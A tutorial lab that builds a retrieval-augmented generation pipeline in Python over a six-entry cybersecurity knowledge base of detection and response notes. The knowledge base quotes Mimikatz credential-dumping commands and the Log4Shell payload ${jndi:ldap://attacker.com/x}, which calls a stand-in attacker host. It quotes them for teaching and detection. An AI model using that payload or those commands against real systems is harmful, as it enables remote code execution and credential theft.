# Lab: The Full RAG Pipeline

You connect the search from the last lab to a language model, and then ask it something that your documents do not know. You need `pip install sentence-transformers scikit-learn` and a model provider: an API key or a local Ollama model. The [overview of the lesson on LLM APIs](../../03_llm_api/README.md) shows the setup.

Steps 1 to 3 also work without a key. The **Run** button of the training site never passes a key on, so start your file in your own terminal. Save it as `03_rag_pipeline.py` in the folder `3_rag_pipeline`, because it loads `llm_client.py` from two folders above.

## Step 1: Load both models

One model makes the vectors, the other writes the answer.

```python
import numpy as np
from sklearn.metrics.pairwise import cosine_similarity
from sentence_transformers import SentenceTransformer
import sys
import os

sys.path.append(os.path.join(os.path.dirname(__file__), "..", ".."))
from llm_client import get_client

embed_model = SentenceTransformer("all-MiniLM-L6-v2")

provider, llm_client = get_client()
print("Embedding model: all-MiniLM-L6-v2")
if llm_client:
    print(f"LLM provider: {provider}")
```

## Step 2: Add the knowledge base and the search

The six documents are shorter versions of the ones you know:

```python
KNOWLEDGE_BASE = {
    "mimikatz": """
Mimikatz extracts plaintext passwords and NTLM hashes from Windows LSASS memory.
Common techniques: sekurlsa::logonpasswords, lsadump::dcsync, kerberos::golden for
Golden Ticket attacks. Detection: monitor LSASS memory access by non-system processes
using Sysmon Event ID 10. Unexpected access to lsass.exe from procdump, taskmgr, or
unsigned binaries triggers high alerts. Mitigations: Credential Guard, disable
WDigest, Protected Users group, LSA Protection.
""",
    "log4shell": """
CVE-2021-44228 Log4Shell is a critical RCE in Apache Log4j2 versions 2.0-beta9 through
2.14.1. Attack vector: inject ${jndi:ldap://attacker.com/x} into any logged field. No
authentication required; CVSS score 10.0. Remediation: upgrade to Log4j 2.17.1 or
later. Detection: outbound LDAP, jndi patterns in web logs.
""",
    "ransomware": """
Ransomware incident response phases: Phase 1 (0-30 min): confirm indicators, find
Patient Zero, do NOT reboot. Phase 2: isolate via VLAN, disable accounts, block C2.
Phase 3: remove persistence, reset credentials, patch initial access vector. Phase 4:
restore from clean backups, monitor for re-infection.
""",
}
```

Then add the other three, and the questions:

```python
KNOWLEDGE_BASE.update({
    "lateral_movement": """
Lateral movement detection: SMB anomalies (Event 4624 type 3), unusual RDP, PsExec/WMI
execution. Pass-the-Hash reuses NTLM hashes. Baseline admin behaviour to detect
anomalies. Alert when admin tools appear on non-admin workstations.
""",
    "phishing": """
Identify phishing by checking SPF/DKIM/DMARC, sender domain age, and URL redirect
chains. Hash attachments and check VirusTotal. Sandbox unknown executables.
Spear-phishing uses OSINT; BEC uses lookalike domains and urgency.
""",
    "network_segmentation": """
Segment: DMZ for internet-facing services, separate VLAN for OT/ICS, isolated network
for DCs. Zero-trust: verify every request, assume breach. Microsegmentation limits
east-west traffic. Document all segment boundaries and authorised communication paths.
""",
})

QUESTIONS = [
    "What Sysmon event ID should I monitor for credential dumping attacks?",
    "What are the first steps when ransomware is detected in my environment?",
    "How can I prevent lateral movement between network segments?",
]
```

The search is the one from the last lab, with 60 words per chunk and 15 words of overlap:

```python
def build_index(kb):
    all_chunks = []
    for doc_id, text in kb.items():
        words = text.split()
        step = 45  # 60 words with 15 words of overlap
        for i in range(0, len(words), step):
            chunk = " ".join(words[i:i + 60])
            if len(chunk.split()) >= 10:
                all_chunks.append((doc_id, chunk))
    idx = embed_model.encode([c[1] for c in all_chunks])
    return all_chunks, idx

def retrieve(query, all_chunks, index, top_k=3):
    q = embed_model.encode([query])
    sims = cosine_similarity(q, index)[0]
    top = np.argsort(sims)[::-1][:top_k]
    return [(float(sims[i]), all_chunks[i][0], all_chunks[i][1]) for i in top]

all_chunks, index = build_index(KNOWLEDGE_BASE)
print(f"Index built: {len(all_chunks)} chunks from {len(KNOWLEDGE_BASE)} documents\n")
```

You should see `Index built: 7 chunks from 6 documents`. Only the Mimikatz text is long enough for a second chunk.

## Step 3: Build the prompt

The function writes each chunk under its source name and puts the rules in front.

```python
def build_rag_prompt(query, top_k=3):
    results = retrieve(query, all_chunks, index, top_k=top_k)
    context = "\n\n".join(
        [f"[Source: {doc_id}]\n{chunk}" for score, doc_id, chunk in results]
    )
    return (
        "You are a security analyst assistant.\n"
        "Answer the user's question using ONLY the information in the context below.\n"
        "If the answer is not in the context, say "
        "'I don't have that information in my knowledge base.'\n"
        "Always cite which [Source: ...] you used.\n"
        "Keep the answer under 150 words.\n\n"
        f"CONTEXT:\n{context}"
    )

print("=== Augmented prompt for question 1 ===")
print(build_rag_prompt(QUESTIONS[0]))
```

Read the context in the output. The first source is `lateral_movement`. The chunk with the answer, Sysmon Event ID 10, comes third. With `top_k=1` the model would never see it.

## Step 4: Ask with and without your documents

The same question goes out twice. Only the second call carries the chunks:

```python
def ask(system, question):
    return llm_client.chat(
        system=system,
        messages=[{"role": "user", "content": question}],
        max_tokens=600,
    )

if llm_client:
    print("\n=== Pure LLM (no context) ===")
    print(ask("You are a security analyst assistant. "
              "Keep the answer under 150 words.", QUESTIONS[0]))

    print("\n=== RAG answer (with retrieved context) ===")
    print(ask(build_rag_prompt(QUESTIONS[0]), QUESTIONS[0]))
```

The wording differs on every run. The first answer may be right too, but it cannot name one of your documents. Check the second one: does it name Event ID 10, and does it cite `[Source: mimikatz]`?

## Step 5: Ask all three questions

```python
if llm_client:
    print("\n=== 3-Question Q&A Session ===\n")
    for question in QUESTIONS:
        results = retrieve(question, all_chunks, index, top_k=3)
        sources = ", ".join(f"{d} ({s:.2f})" for s, d, _ in results)
        print(f"Q: {question}")
        print(f"Retrieved: {sources}")
        print(f"A: {ask(build_rag_prompt(question), question)}\n")
```

The answers vary, but the sources are always the same:

```text
Retrieved: lateral_movement (0.48), mimikatz (0.45), mimikatz (0.43)
Retrieved: ransomware (0.66), phishing (0.27), mimikatz (0.23)
Retrieved: network_segmentation (0.28), lateral_movement (0.26), mimikatz (0.04)
```

The last chunk of the third question scores 0.04 and does not fit at all. Top 3 returns three chunks, even if only two are useful.

## Step 6: Ask something it cannot know (bonus)

```python
OUT_OF_SCOPE = "What is the best antivirus software to buy?"
print("\n=== Out-of-scope question ===")
for score, doc_id, chunk in retrieve(OUT_OF_SCOPE, all_chunks, index):
    print(f"  {score:.4f} | {doc_id} | {chunk[:60]}...")
if llm_client:
    print(f"\nRAG answer: {ask(build_rag_prompt(OUT_OF_SCOPE), OUT_OF_SCOPE)}")
```

The best chunk scores 0.26, almost as much as the best chunk of the third question. So the score cannot catch this case. The rule in the prompt has to: the model should say that it does not have the information, and not recommend a product.
